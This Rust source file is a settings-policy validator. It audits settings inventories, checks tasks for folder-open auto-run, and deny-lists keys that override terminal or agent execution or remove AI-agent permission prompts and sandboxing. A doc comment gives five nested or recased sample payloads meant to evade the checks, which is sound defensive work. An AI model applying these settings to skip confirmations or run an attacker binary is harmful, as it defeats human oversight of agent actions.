//! Security policy checks and full repository integrity validator (`vsp dev validate`).
//!
//! Includes the nested-safe autonomy/exec-override deny-list defeating all 5 N1 payloads,
//! strict Marketplace VSIX URL (with mandatory userinfo redaction) & pin validation, setting
//! scope enforcement, recursive scalar-leaf & object-vs-leaf collision checking, and UX
//! symmetry verification.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};

use serde::Serialize;
use serde_json::{Map, Value};

use crate::jsonc::{
    parse_jsonc_settings_object, parse_jsonc_value, read_strict_json, read_strict_json_value,
};
use crate::model::{
    is_json_integer_value, CodeProfileBundle, ExtensionLifecycle, ExtensionStatus, JsonValueType,
    ModuleDefinition, ModuleKind, PinsLoadState, SettingScope, TypedJsonValue, UxPreset,
    WorkspaceCatalog, COMPILER_UNION_KEYS,
};
use crate::provenance::check_path_contained;
use crate::resolver::{
    compile_canonical_profile_settings, compile_canonical_profile_settings_from_resolved,
    resolve_modules, resolve_profile_recipe, sha256_hex, ResolveRequest,
};
use crate::schema_loader::{
    embedded_snapshot_files, AutonomyDenyListPolicy, PolicyManifest, SettingsInventoryManifest,
    EMBEDDED_ROOT_LABEL, SETTINGS_INVENTORY_REL_PATH,
};
use crate::types::{redact_url_userinfo, Sha256Hex, VsixDownloadUrl};
use crate::validation::{ValidationCode, ValidationIssue};

/// Execution-override keys denied anywhere in configuration (matched case-insensitively
/// against both leaf keys and joined dot-paths).
pub const EXEC_OVERRIDE_KEYS: &[&str] = &[
    "claudeCode.claudeProcessWrapper",
    "claudeCode.environmentVariables",
    "antigravity.serverArgs",
    "antigravity.releaseBaseUrl",
    "antigravity.caCertificates",
    "chatgpt.cliExecutable",
];

/// Execution-override key prefixes denied anywhere in configuration. A key is denied when
/// it equals a prefix or continues it with `.` (for example
/// `terminal.integrated.profiles.osx`). Matching is case-insensitive and also covers nested
/// objects and `[language]` blocks.
///
/// These settings select the program, arguments, and environment of the integrated
/// terminal, so an untrusted bundle or override could use them to run an attacker binary.
/// `vsp` adds its own RTK terminal profile after the deny-list check.
pub const EXEC_OVERRIDE_KEY_PREFIXES: &[&str] = &[
    "terminal.integrated.profiles",
    "terminal.integrated.env",
    "terminal.integrated.automationProfile",
    "terminal.integrated.defaultProfile",
];

/// Built-in boolean keys that are unconditionally denied when evaluated to `true` (typed or
/// string `"true"`), even when loading an external `--catalog` whose `policy.jsonc` omits
/// autonomy rules.
pub const FLOOR_DENY_TRUE_KEYS: &[&str] = &[
    "claudeCode.allowDangerouslySkipPermissions",
    "geminicodeassist.agentYoloMode",
    "chat.agent.sandbox.allowUnsandboxedCommands",
    "chat.agentHost.browserUse.enabled",
    "chat.agentHost.devContainer.credentialForwarding.enabled",
];

/// `claudeCode.initialPermissionMode` values that remove the per-action confirmation.
const DENIED_PERMISSION_MODES: &[&str] = &["bypassPermissions", "acceptEdits"];

/// Individual policy or validation violation emitted by [`validate_repository`] and security
/// policy checks.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PolicyViolation {
    /// File or logical source where the violation was found.
    pub source: String,
    /// Human-readable description of the violation.
    pub message: String,
    /// Optional structured JSON/JSONC field path where the violation occurred.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    /// Optional machine-readable validation code.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub code: Option<ValidationCode>,
}

impl PolicyViolation {
    /// Creates a [`PolicyViolation`] with only `source` and `message`.
    #[must_use]
    pub fn new(source: impl Into<String>, message: impl Into<String>) -> Self {
        Self {
            source: source.into(),
            message: message.into(),
            path: None,
            code: None,
        }
    }

    /// Creates a [`PolicyViolation`] tagged with a machine-readable [`ValidationCode`].
    #[must_use]
    pub fn with_code(
        source: impl Into<String>,
        code: ValidationCode,
        message: impl Into<String>,
    ) -> Self {
        Self {
            source: source.into(),
            message: message.into(),
            path: None,
            code: Some(code),
        }
    }

    /// Creates a [`PolicyViolation`] carrying an explicit field path and [`ValidationCode`].
    #[must_use]
    pub fn with_details(
        source: impl Into<String>,
        path: impl Into<String>,
        code: ValidationCode,
        message: impl Into<String>,
    ) -> Self {
        let path_str = path.into();
        Self {
            source: source.into(),
            message: message.into(),
            path: (!path_str.is_empty()).then_some(path_str),
            code: Some(code),
        }
    }
}

impl From<ValidationIssue> for PolicyViolation {
    fn from(issue: ValidationIssue) -> Self {
        let path = (!issue.path.is_empty()).then(|| issue.path.to_string());
        Self {
            source: issue.source,
            message: issue.message,
            path,
            code: Some(issue.code),
        }
    }
}

/// Aggregated report returned by [`validate_repository`].
#[derive(Debug, Clone, Serialize)]
pub struct ValidationReport {
    /// Total JSON/JSONC/bundle files checked.
    pub checked_files: usize,
    /// List of all detected violations (empty when valid).
    pub violations: Vec<PolicyViolation>,
    /// Advisory warnings that do not fail validation (for example unknown pack setting keys
    /// while inventory coverage is still incomplete). Omitted from JSON when empty.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub warnings: Vec<PolicyViolation>,
}

/// Structured offline audit result for [`audit_settings_inventory`].
#[derive(Debug, Clone, Default)]
pub struct SettingsInventoryAudit {
    /// Hard validation violations (tampered digest, stale baseline/lockfile version, or
    /// unknown pack keys once pack extension coverage is complete).
    pub violations: Vec<PolicyViolation>,
    /// Advisory warnings (unknown pack setting keys while any pack extension lacks coverage).
    pub warnings: Vec<PolicyViolation>,
    /// `true` when every extension referenced by any pack is covered in the inventory.
    pub pack_coverage_complete: bool,
    /// Number of distinct pack-referenced extensions covered by the inventory.
    pub covered_pack_extensions: usize,
    /// Total distinct extensions referenced across all packs.
    pub total_pack_extensions: usize,
    /// Undeclared pack setting keys discovered as `(pack_id, setting_key)` pairs.
    pub unknown_keys: Vec<(String, String)>,
    /// Default-valued pack setting keys not covered by `pinnedByIntent` as
    /// `(pack_id, setting_key)` pairs.
    pub redundant_keys: Vec<(String, String)>,
}

/// Audits a [`SettingsInventoryManifest`] offline against `catalog`'s policy baseline,
/// lockfile versions, and all pack setting declarations.
#[must_use]
pub fn audit_settings_inventory(
    catalog: &WorkspaceCatalog,
    inventory: &SettingsInventoryManifest,
) -> SettingsInventoryAudit {
    let mut out = SettingsInventoryAudit::default();

    // 1. Self-verifying SHA-256 content digest check (defense-in-depth against tampering).
    match inventory.verify_digest() {
        Ok(true) => {}
        Ok(false) => {
            out.violations.push(PolicyViolation::with_details(
                SETTINGS_INVENTORY_REL_PATH,
                "contentSha256",
                ValidationCode::PolicyViolation,
                format!(
                    "{SETTINGS_INVENTORY_REL_PATH}: contentSha256 digest mismatch; regenerate with `vsp --catalog . dev inventory --write`"
                ),
            ));
        }
        Err(err) => {
            out.violations.push(PolicyViolation::with_details(
                SETTINGS_INVENTORY_REL_PATH,
                "contentSha256",
                ValidationCode::PolicyViolation,
                format!("{SETTINGS_INVENTORY_REL_PATH}: failed to verify digest: {err}"),
            ));
        }
    }

    // 2. Policy baseline parity check.
    if let Some(policy) = &catalog.policy {
        if inventory.baseline_version != policy.vscode_version {
            out.violations.push(PolicyViolation::with_details(
                SETTINGS_INVENTORY_REL_PATH,
                "baselineVersion",
                ValidationCode::CrossFieldConflict,
                format!(
                    "settings inventory baselineVersion ({}) does not match policy vscodeVersion ({}); regenerate with `vsp --catalog . dev inventory --write`",
                    inventory.baseline_version, policy.vscode_version
                ),
            ));
        }
    }

    // 3. Lockfile currency check: any version drift or missing/removed extension fails closed.
    if let Some(lockfile) = &catalog.lockfile {
        for (ext_id, entry) in &lockfile.extensions {
            if let Some(locked_ver) = entry.version() {
                if let Some(rec) = inventory.extensions.get(ext_id) {
                    if rec.version != locked_ver.as_str() {
                        out.violations.push(PolicyViolation::with_details(
                            SETTINGS_INVENTORY_REL_PATH,
                            format!("extensions.{ext_id}.version"),
                            ValidationCode::CrossFieldConflict,
                            format!(
                                "settings inventory is stale for '{ext_id}': built from version {}, lockfile pins {}; regenerate with `vsp --catalog . dev inventory --write`",
                                rec.version, locked_ver
                            ),
                        ));
                    }
                } else if let Some(unc) = inventory.uncovered_extensions.get(ext_id) {
                    if unc.locked_version.as_deref() != Some(locked_ver.as_str()) {
                        out.violations.push(PolicyViolation::with_details(
                            SETTINGS_INVENTORY_REL_PATH,
                            format!("uncoveredExtensions.{ext_id}.lockedVersion"),
                            ValidationCode::CrossFieldConflict,
                            format!(
                                "settings inventory is stale for uncovered extension '{ext_id}': recorded {}, lockfile pins {}; regenerate with `vsp --catalog . dev inventory --write`",
                                unc.locked_version.as_deref().unwrap_or("<none>"),
                                locked_ver
                            ),
                        ));
                    }
                } else {
                    out.violations.push(PolicyViolation::with_details(
                        SETTINGS_INVENTORY_REL_PATH,
                        format!("extensions.{ext_id}"),
                        ValidationCode::CrossFieldConflict,
                        format!(
                            "settings inventory is missing locked extension '{ext_id}@{locked_ver}'; regenerate with `vsp --catalog . dev inventory --write`"
                        ),
                    ));
                }
            } else if !inventory.extensions.contains_key(ext_id)
                && !inventory.uncovered_extensions.contains_key(ext_id)
            {
                out.violations.push(PolicyViolation::with_details(
                    SETTINGS_INVENTORY_REL_PATH,
                    format!("extensions.{ext_id}"),
                    ValidationCode::CrossFieldConflict,
                    format!(
                        "settings inventory is missing lockfile extension '{ext_id}'; regenerate with `vsp --catalog . dev inventory --write`"
                    ),
                ));
            }
        }

        for ext_id in inventory
            .extensions
            .keys()
            .chain(inventory.uncovered_extensions.keys())
        {
            if !lockfile.extensions.contains_key(ext_id) {
                out.violations.push(PolicyViolation::with_details(
                    SETTINGS_INVENTORY_REL_PATH,
                    format!("extensions.{ext_id}"),
                    ValidationCode::CrossFieldConflict,
                    format!(
                        "settings inventory records stale extension '{ext_id}' absent from vsp.lock.json; regenerate with `vsp --catalog . dev inventory --write`"
                    ),
                ));
            }
        }
    }

    // 4. Pack setting key validation (warning mode until every pack extension is covered).
    let mut pack_ext_ids: BTreeSet<String> = BTreeSet::new();
    for def in catalog.modules.values() {
        for ext_id in def
            .manifest
            .extensions
            .workspace
            .iter()
            .chain(def.manifest.extensions.profile.iter())
        {
            pack_ext_ids.insert(ext_id.to_ascii_lowercase());
        }
    }
    out.total_pack_extensions = pack_ext_ids.len();
    out.covered_pack_extensions = pack_ext_ids
        .iter()
        .filter(|id| inventory.extensions.contains_key(*id))
        .count();
    out.pack_coverage_complete = inventory.is_pack_coverage_complete(&pack_ext_ids);

    for def in catalog.modules.values() {
        let pinned_for_pack = catalog.pinned_by_intent_for_pack(&def.manifest.id);
        let enforce_no_redundant =
            def.manifest.id == "rust" || pinned_for_pack.is_some_and(|m| !m.is_empty());
        for (scope_name, rel_opt, map_opt) in [
            (
                "workspace",
                &def.manifest.settings.workspace,
                &def.workspace_settings,
            ),
            (
                "profile",
                &def.manifest.settings.profile,
                &def.profile_settings,
            ),
        ] {
            let (Some(rel), Some(map)) = (rel_opt, map_opt) else {
                continue;
            };
            let src = module_settings_label(catalog, def, scope_name, rel);
            let mut seen_keys: BTreeSet<String> = BTreeSet::new();
            for (top_key, val) in map {
                if top_key.starts_with('[') && top_key.ends_with(']') {
                    if let Some(inner) = val.as_object() {
                        for inner_key in inner.keys() {
                            if seen_keys.insert(inner_key.clone()) {
                                check_inventory_pack_key(
                                    inventory,
                                    &def.manifest.id,
                                    &src,
                                    inner_key,
                                    &format!("{top_key}.{inner_key}"),
                                    &mut out,
                                );
                            }
                        }
                    }
                } else {
                    if seen_keys.insert(top_key.clone()) {
                        check_inventory_pack_key(
                            inventory,
                            &def.manifest.id,
                            &src,
                            top_key,
                            top_key,
                            &mut out,
                        );
                    }
                    // Decoupled from `seen_keys`: `[lang]` override blocks sort before lowercase
                    // top-level keys (`[` ASCII 91 < `a` ASCII 97) and must never mask a redundant
                    // top-level default-valued setting with the same name.
                    if enforce_no_redundant {
                        check_inventory_redundant_pack_key(
                            inventory,
                            &def.manifest.id,
                            &src,
                            top_key,
                            val,
                            pinned_for_pack,
                            &mut out,
                        );
                    }
                }
            }
        }
    }

    out
}

fn check_inventory_redundant_pack_key(
    inventory: &SettingsInventoryManifest,
    pack_id: &str,
    src: &str,
    setting_key: &str,
    val: &Value,
    pinned_for_pack: Option<&BTreeMap<String, String>>,
    out: &mut SettingsInventoryAudit,
) {
    let Some(entry) = inventory.lookup_setting(setting_key) else {
        return;
    };
    if entry.default.as_ref() != Some(val) {
        return;
    }
    let is_pinned = pinned_for_pack
        .and_then(|m| m.get(setting_key))
        .is_some_and(|reason| !reason.trim().is_empty());
    if is_pinned {
        return;
    }
    out.redundant_keys
        .push((pack_id.to_string(), setting_key.to_string()));
    out.violations.push(PolicyViolation::with_details(
        src,
        setting_key,
        ValidationCode::PolicyViolation,
        format!(
            "pack '{pack_id}' sets redundant default-valued setting '{setting_key}' (matches locked default {val} from {}); remove it or declare a reason in pinnedByIntent",
            entry.source.as_deref().unwrap_or("inventory")
        ),
    ));
}

fn check_inventory_pack_key(
    inventory: &SettingsInventoryManifest,
    pack_id: &str,
    src: &str,
    setting_key: &str,
    path_label: &str,
    out: &mut SettingsInventoryAudit,
) {
    if inventory.declares_setting(setting_key) {
        return;
    }
    out.unknown_keys
        .push((pack_id.to_string(), setting_key.to_string()));
    let issue = PolicyViolation::with_details(
        src,
        path_label,
        ValidationCode::PolicyViolation,
        format!(
            "pack '{pack_id}' sets setting '{setting_key}' not declared in {SETTINGS_INVENTORY_REL_PATH} (baseline {})",
            inventory.baseline_version
        ),
    );
    if out.pack_coverage_complete {
        out.violations.push(issue);
    } else {
        out.warnings.push(issue);
    }
}

impl ValidationReport {
    /// Returns `true` when zero violations were found.
    #[must_use]
    pub fn is_ok(&self) -> bool {
        self.violations.is_empty()
    }

    /// Appends a structured [`ValidationIssue`] into [`Self::violations`].
    pub fn push_issue(&mut self, issue: ValidationIssue) {
        self.violations.push(PolicyViolation::from(issue));
    }

    /// Appends an iterator of structured [`ValidationIssue`]s into [`Self::violations`].
    pub fn extend_issues(&mut self, issues: impl IntoIterator<Item = ValidationIssue>) {
        self.violations
            .extend(issues.into_iter().map(PolicyViolation::from));
    }
}

/// Normalizes typed JSON booleans and case-insensitive `"true"`/`"false"` strings.
#[must_use]
pub fn normalize_bool(value: &Value) -> Option<bool> {
    match value {
        Value::Bool(b) => Some(*b),
        Value::String(s) => {
            if s.eq_ignore_ascii_case("true") {
                Some(true)
            } else if s.eq_ignore_ascii_case("false") {
                Some(false)
            } else {
                None
            }
        }
        _ => None,
    }
}

/// Checks whether a leaf key or its joined dotted path matches `target` case-insensitively.
#[must_use]
pub fn matches_key_or_path(leaf_key: &str, joined_path: &str, target: &str) -> bool {
    let t = target.to_ascii_lowercase();
    let kl = leaf_key.to_ascii_lowercase();
    let pl = joined_path.to_ascii_lowercase();
    kl == t || pl == t || pl.ends_with(&format!(".{t}"))
}

/// Checks whether a leaf key or its joined dotted path equals `prefix` or continues it with
/// `.`, at the start or after a `.` (case-insensitive). This also matches a nested object
/// path (`terminal` -> `integrated` -> `profiles`) and a key inside a `[language]` block.
#[must_use]
pub fn matches_key_prefix(leaf_key: &str, joined_path: &str, prefix: &str) -> bool {
    let p = prefix.to_ascii_lowercase();
    [leaf_key, joined_path].iter().any(|candidate| {
        let c = candidate.to_ascii_lowercase();
        c == p
            || c.starts_with(&format!("{p}."))
            || c.ends_with(&format!(".{p}"))
            || c.contains(&format!(".{p}."))
    })
}

/// Inspects a VS Code `tasks.json` document for tasks that run without a user action.
///
/// A task with `runOptions.runOn == "folderOpen"` starts when the folder opens, so a
/// managed workspace file must never contain one. The check is recursive and
/// case-insensitive.
#[must_use]
pub fn check_tasks_denylist(tasks_doc: &Value, label: &str) -> Vec<PolicyViolation> {
    fn walk(value: &Value, path: &mut Vec<String>, label: &str, out: &mut Vec<PolicyViolation>) {
        match value {
            Value::Object(map) => {
                for (key, val) in map {
                    path.push(key.clone());
                    if key.eq_ignore_ascii_case("runOn")
                        && val
                            .as_str()
                            .is_some_and(|s| s.eq_ignore_ascii_case("folderOpen"))
                    {
                        out.push(PolicyViolation::with_details(
                            label,
                            path.join("."),
                            ValidationCode::AutonomyPolicy,
                            "forbidden auto-run task: runOptions.runOn=folderOpen",
                        ));
                    }
                    walk(val, path, label, out);
                    path.pop();
                }
            }
            Value::Array(items) => {
                for (idx, item) in items.iter().enumerate() {
                    path.push(format!("[{idx}]"));
                    walk(item, path, label, out);
                    path.pop();
                }
            }
            _ => {}
        }
    }
    let mut violations = Vec::new();
    let mut path = Vec::new();
    walk(tasks_doc, &mut path, label, &mut violations);
    violations
}

/// One entry of [`flatten_setting_paths`].
#[derive(Debug, Clone, PartialEq)]
pub struct FlatSetting<'a> {
    /// Dotted setting key (for example `telemetry.telemetryLevel`).
    pub key: String,
    /// Value at that key.
    pub value: &'a Value,
    /// `true` when the entry is inside a `[language]` block.
    pub in_language_block: bool,
}

/// Flattens a settings map into dotted keys for key-based lints.
///
/// Each top-level entry is emitted. A nested object is also emitted with its joined dotted
/// path (`{"telemetry": {"telemetryLevel": ..}}` gives `telemetry.telemetryLevel`), and the
/// entries of a `[language]` block are emitted with their own keys. A lint that looks up
/// only top-level keys would miss both forms.
#[must_use]
pub fn flatten_setting_paths(map: &Map<String, Value>) -> Vec<FlatSetting<'_>> {
    fn walk<'a>(
        prefix: &str,
        in_lang: bool,
        map: &'a Map<String, Value>,
        out: &mut Vec<FlatSetting<'a>>,
    ) {
        for (key, value) in map {
            let is_lang_block = key.starts_with('[') && key.ends_with(']');
            let path = if prefix.is_empty() || is_lang_block {
                key.clone()
            } else {
                format!("{prefix}.{key}")
            };
            out.push(FlatSetting {
                key: path.clone(),
                value,
                in_language_block: in_lang,
            });
            if let Value::Object(inner) = value {
                if is_lang_block {
                    walk("", true, inner, out);
                } else {
                    walk(&path, in_lang, inner, out);
                }
            }
        }
    }
    let mut out = Vec::new();
    walk("", false, map, &mut out);
    out
}

/// Returns `true` ONLY when `leaf_key` is the exact canonical key
/// `"chat.tools.edits.autoApprove"` (exact case, non-nested) and `value` is a JSON object
/// whose every entry value is strictly the JSON boolean `false` (rejecting `true`, string
/// `"false"`, numbers, arrays, and nested objects).
#[must_use]
pub fn is_safe_edits_autoapprove_exception(leaf_key: &str, value: &Value) -> bool {
    leaf_key == "chat.tools.edits.autoApprove"
        && matches!(
            value,
            Value::Object(map) if map.values().all(|v| matches!(v, Value::Bool(false)))
        )
}

/// Validates a declarative regex-subset pattern from `catalog/policy.jsonc`
/// (`autonomyDenyList.patterns`), failing closed on unsupported regex metacharacters
/// (`|`, `[...]`, `(...)`, `{...}`), dangling backslashes, interior unescaped `^`/`$`,
/// empty patterns, or malformed quantifiers.
///
/// Supported syntax: optional leading `^` (matching start-of-key or dot segment boundary
/// `(^|\.)`), optional trailing `$`, `.`, `*`, `+`, `?`, and backslash-escaped literals,
/// always matched ASCII case-insensitively.
///
/// # Errors
///
/// Returns a human-readable error message when `pattern` uses unsupported or malformed syntax.
pub fn validate_autonomy_pattern(pattern: &str) -> Result<(), String> {
    if pattern.is_empty() {
        return Err("pattern must not be empty".to_string());
    }
    let mut chars = pattern.chars().peekable();
    if chars.peek() == Some(&'^') {
        chars.next();
    }
    let mut saw_atom = false;
    let mut last_was_atom = false;
    while let Some(ch) = chars.next() {
        match ch {
            '\\' => {
                if chars.next().is_none() {
                    return Err("trailing unescaped backslash '\\'".to_string());
                }
                saw_atom = true;
                last_was_atom = true;
            }
            '|' | '[' | ']' | '(' | ')' | '{' | '}' => {
                return Err(format!(
                    "unsupported regex metacharacter '{ch}' (escape with '\\{ch}' to match literally)"
                ));
            }
            '^' => {
                return Err("unescaped '^' is only supported at pattern start".to_string());
            }
            '$' => {
                if chars.peek().is_some() {
                    return Err("unescaped '$' is only supported at pattern end".to_string());
                }
                last_was_atom = false;
            }
            '*' | '+' | '?' => {
                if !last_was_atom {
                    return Err(format!("quantifier '{ch}' must follow an atom"));
                }
                last_was_atom = false;
            }
            _ => {
                saw_atom = true;
                last_was_atom = true;
            }
        }
    }
    if !saw_atom {
        return Err("pattern must match at least one character".to_string());
    }
    Ok(())
}

/// Checks whether a key or dotted path matches `(^|\.)chat\.tools\..*autoapprov` case-insensitively.
#[must_use]
pub fn matches_chat_tools_autoapprove(text: &str) -> bool {
    let lc = text.to_ascii_lowercase();
    if let Some(tail) = lc.strip_prefix("chat.tools.") {
        if tail.contains("autoapprov") {
            return true;
        }
    }
    let mut rest = lc.as_str();
    while let Some(idx) = rest.find(".chat.tools.") {
        let tail = &rest[idx + ".chat.tools.".len()..];
        if tail.contains("autoapprov") {
            return true;
        }
        rest = tail;
    }
    false
}

#[derive(Clone, Copy)]
enum PatternAtom {
    Any,
    Lit(char),
}

impl PatternAtom {
    fn matches(self, ch: char) -> bool {
        match self {
            Self::Any => true,
            Self::Lit(c) => c == ch,
        }
    }
}

#[derive(Clone, Copy)]
enum PatternQuant {
    One,
    ZeroOrMore,
    OneOrMore,
    ZeroOrOne,
}

enum CompiledAutonomyPattern {
    Empty,
    ChatToolsAutoApprove,
    Nfa {
        anchored_start: bool,
        anchored_end: bool,
        tokens: Vec<(PatternAtom, PatternQuant)>,
    },
}

impl CompiledAutonomyPattern {
    fn compile(pattern: &str) -> Self {
        if pattern.is_empty() {
            return Self::Empty;
        }
        if pattern.eq_ignore_ascii_case(r"^chat\.tools\..*autoApprove$")
            || pattern.eq_ignore_ascii_case(r"^chat\.tools\..*autoApprov")
        {
            return Self::ChatToolsAutoApprove;
        }
        let pat_lc = pattern.to_ascii_lowercase();
        let mut pat_chars = pat_lc.chars().peekable();
        let mut anchored_start = false;
        if pat_chars.peek() == Some(&'^') {
            anchored_start = true;
            pat_chars.next();
        }

        let mut raw_tokens: Vec<(PatternAtom, PatternQuant, bool)> = Vec::new();
        while let Some(ch) = pat_chars.next() {
            let (atom, is_unescaped_dollar) = if ch == '\\' {
                match pat_chars.next() {
                    Some(escaped) => (PatternAtom::Lit(escaped), false),
                    None => (PatternAtom::Lit('\\'), false),
                }
            } else if ch == '.' {
                (PatternAtom::Any, false)
            } else if ch == '$' {
                (PatternAtom::Lit('$'), true)
            } else {
                (PatternAtom::Lit(ch), false)
            };

            let quant = match pat_chars.peek() {
                Some('*') => {
                    pat_chars.next();
                    PatternQuant::ZeroOrMore
                }
                Some('+') => {
                    pat_chars.next();
                    PatternQuant::OneOrMore
                }
                Some('?') => {
                    pat_chars.next();
                    PatternQuant::ZeroOrOne
                }
                _ => PatternQuant::One,
            };
            raw_tokens.push((atom, quant, is_unescaped_dollar));
        }

        let mut anchored_end = false;
        if let Some(&(_, PatternQuant::One, true)) = raw_tokens.last() {
            anchored_end = true;
            raw_tokens.pop();
        }

        let tokens = raw_tokens.into_iter().map(|(a, q, _)| (a, q)).collect();
        Self::Nfa {
            anchored_start,
            anchored_end,
            tokens,
        }
    }

    fn matches(&self, text: &str) -> bool {
        match self {
            Self::Empty => false,
            Self::ChatToolsAutoApprove => matches_chat_tools_autoapprove(text),
            Self::Nfa {
                anchored_start,
                anchored_end,
                tokens,
            } => {
                let chars: Vec<char> = text.to_ascii_lowercase().chars().collect();
                let mut dp = Vec::with_capacity(chars.len() + 1);
                let mut next = Vec::with_capacity(chars.len() + 1);

                let mut match_from = |start: usize| -> bool {
                    let slice = &chars[start..];
                    let n = slice.len();
                    dp.clear();
                    dp.resize(n + 1, false);
                    dp[0] = true;

                    for &(atom, quant) in tokens {
                        next.clear();
                        next.resize(n + 1, false);
                        match quant {
                            PatternQuant::One => {
                                for i in 0..n {
                                    if dp[i] && atom.matches(slice[i]) {
                                        next[i + 1] = true;
                                    }
                                }
                            }
                            PatternQuant::ZeroOrOne => {
                                for i in 0..=n {
                                    if dp[i] {
                                        next[i] = true;
                                        if i < n && atom.matches(slice[i]) {
                                            next[i + 1] = true;
                                        }
                                    }
                                }
                            }
                            PatternQuant::ZeroOrMore => {
                                next.copy_from_slice(&dp);
                                for i in 0..n {
                                    if next[i] && atom.matches(slice[i]) {
                                        next[i + 1] = true;
                                    }
                                }
                            }
                            PatternQuant::OneOrMore => {
                                for i in 0..n {
                                    if (dp[i] || next[i]) && atom.matches(slice[i]) {
                                        next[i + 1] = true;
                                    }
                                }
                            }
                        }
                        std::mem::swap(&mut dp, &mut next);
                    }

                    if *anchored_end {
                        dp[n]
                    } else {
                        dp.iter().any(|&b| b)
                    }
                };

                if *anchored_start {
                    if match_from(0) {
                        return true;
                    }
                    for (idx, &ch) in chars.iter().enumerate() {
                        if ch == '.' && match_from(idx + 1) {
                            return true;
                        }
                    }
                    false
                } else {
                    (0..=chars.len()).any(match_from)
                }
            }
        }
    }
}

struct CompiledAutonomyPolicy<'a> {
    raw: &'a AutonomyDenyListPolicy,
    extra_patterns: Vec<CompiledAutonomyPattern>,
    extra_substrings_lc: Vec<(String, String)>,
}

impl<'a> CompiledAutonomyPolicy<'a> {
    fn compile(raw: &'a AutonomyDenyListPolicy) -> Self {
        let extra_patterns = raw
            .patterns
            .iter()
            .filter(|pat| {
                !pat.eq_ignore_ascii_case(r"^chat\.tools\..*autoApprove$")
                    && !pat.eq_ignore_ascii_case(r"^chat\.tools\..*autoApprov")
            })
            .map(|pat| CompiledAutonomyPattern::compile(pat))
            .collect();
        let extra_substrings_lc = raw
            .deny_value_substrings
            .iter()
            .filter(|s| {
                !s.is_empty()
                    && !s.eq_ignore_ascii_case("bypassPermissions")
                    && !s.eq_ignore_ascii_case("--dangerously-skip-permissions")
            })
            .map(|s| (s.clone(), s.to_ascii_lowercase()))
            .collect();
        Self {
            raw,
            extra_patterns,
            extra_substrings_lc,
        }
    }
}

/// Matches a declarative regex-subset pattern from `catalog/policy.jsonc`
/// (`autonomyDenyList.patterns`) case-insensitively in linear-space DP (`O(P * N)`), supporting
/// `^`, `$`, `.`, `*`, `+`, `?`, and backslash-escaped literals without external regex
/// dependencies or backtracking blowup.
#[must_use]
pub fn matches_autonomy_pattern(pattern: &str, text: &str) -> bool {
    CompiledAutonomyPattern::compile(pattern).matches(text)
}

/// Structured result of an autonomy deny-list inspection separating hard policy violations
/// from advisory warnings (such as `warnValues` migration rules and audit-only `auditKeys`).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct AutonomyAuditResult {
    /// Hard autonomy and execution-override policy violations (fail closed).
    pub violations: Vec<PolicyViolation>,
    /// Advisory warnings and audit-only notices (do not fail non-strict validation).
    pub warnings: Vec<PolicyViolation>,
}

/// Structured read-only audit of a workspace's `.vscode/settings.json` against the autonomy
/// deny-list.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct WorkspaceAutonomyAudit {
    /// Path to `.vscode/settings.json` when present and inspected.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub settings_path: Option<PathBuf>,
    /// Hard autonomy policy violations found in the workspace settings file.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub violations: Vec<PolicyViolation>,
    /// Advisory autonomy warnings and audit-only notices found in the workspace settings file.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub warnings: Vec<PolicyViolation>,
}

impl WorkspaceAutonomyAudit {
    /// Returns `true` when zero hard violations and zero advisory warnings were found.
    #[must_use]
    pub fn is_clean(&self) -> bool {
        self.violations.is_empty() && self.warnings.is_empty()
    }
}

/// Recursively inspects a parsed JSON document against the built-in autonomy and
/// execution-override safety floor.
///
/// Defeats all 5 N1 nested/string/case-variation payloads:
/// 1. `{"chat.tools.autoApprove": true}`
/// 2. `{"chat": {"tools": {"autoApprove": true}}}`
/// 3. `{"chat": {"tools.terminal.autoApprove": true}}`
/// 4. `{"claudeCode": {"claudeProcessWrapper": "/tmp/x"}}`
/// 5. `{"claudeCode.allowDangerouslySkipPermissions": "true"}`
#[must_use]
pub fn check_autonomy_denylist(value: &Value, label: &str) -> Vec<PolicyViolation> {
    check_autonomy_denylist_with_policy(value, label, None)
}

/// Recursively inspects a parsed JSON document against the union of the built-in autonomy /
/// execution-override safety floor and any declarative rules declared in
/// `catalog/policy.jsonc` ([`AutonomyDenyListPolicy`]).
///
/// Declarative policy rules can only add restrictions on top of the built-in floor; omitting
/// a rule from `policy` never weakens built-in security checks.
#[must_use]
pub fn check_autonomy_denylist_with_policy(
    value: &Value,
    label: &str,
    policy: Option<&AutonomyDenyListPolicy>,
) -> Vec<PolicyViolation> {
    check_autonomy_denylist_detailed_with_policy(value, label, policy).violations
}

/// Recursively inspects a parsed JSON document against the built-in floor and declarative
/// [`AutonomyDenyListPolicy`], returning both hard violations and advisory warnings/audit
/// notices (`warnValues`, `auditKeys`).
#[must_use]
pub fn check_autonomy_denylist_detailed_with_policy(
    value: &Value,
    label: &str,
    policy: Option<&AutonomyDenyListPolicy>,
) -> AutonomyAuditResult {
    let mut out = AutonomyAuditResult::default();
    let mut path = Vec::new();
    let compiled = policy.map(CompiledAutonomyPolicy::compile);
    inspect_autonomy_node(
        value,
        &mut path,
        label,
        compiled.as_ref(),
        &mut out.violations,
        &mut out.warnings,
    );
    out
}

/// Inspects a workspace's `.vscode/settings.json` strictly read-only against the autonomy
/// deny-list (built-in floor + declarative catalog rules + advisory warnings/audit keys).
///
/// Never creates, modifies, or follows symlinks escaping `workspace_root`.
#[must_use]
pub fn audit_workspace_autonomy_settings(
    catalog: &WorkspaceCatalog,
    workspace_root: &Path,
) -> WorkspaceAutonomyAudit {
    let ws_settings = workspace_root.join(".vscode/settings.json");
    if fs::symlink_metadata(&ws_settings).is_err() {
        return WorkspaceAutonomyAudit::default();
    }
    let Ok(contained) = check_path_contained(workspace_root, &ws_settings) else {
        return WorkspaceAutonomyAudit {
            settings_path: Some(ws_settings.clone()),
            violations: vec![PolicyViolation::with_code(
                ws_settings.display().to_string(),
                ValidationCode::UnsafePath,
                format!(
                    "refusing to inspect workspace settings escaping workspace root: {}",
                    ws_settings.display()
                ),
            )],
            warnings: Vec::new(),
        };
    };
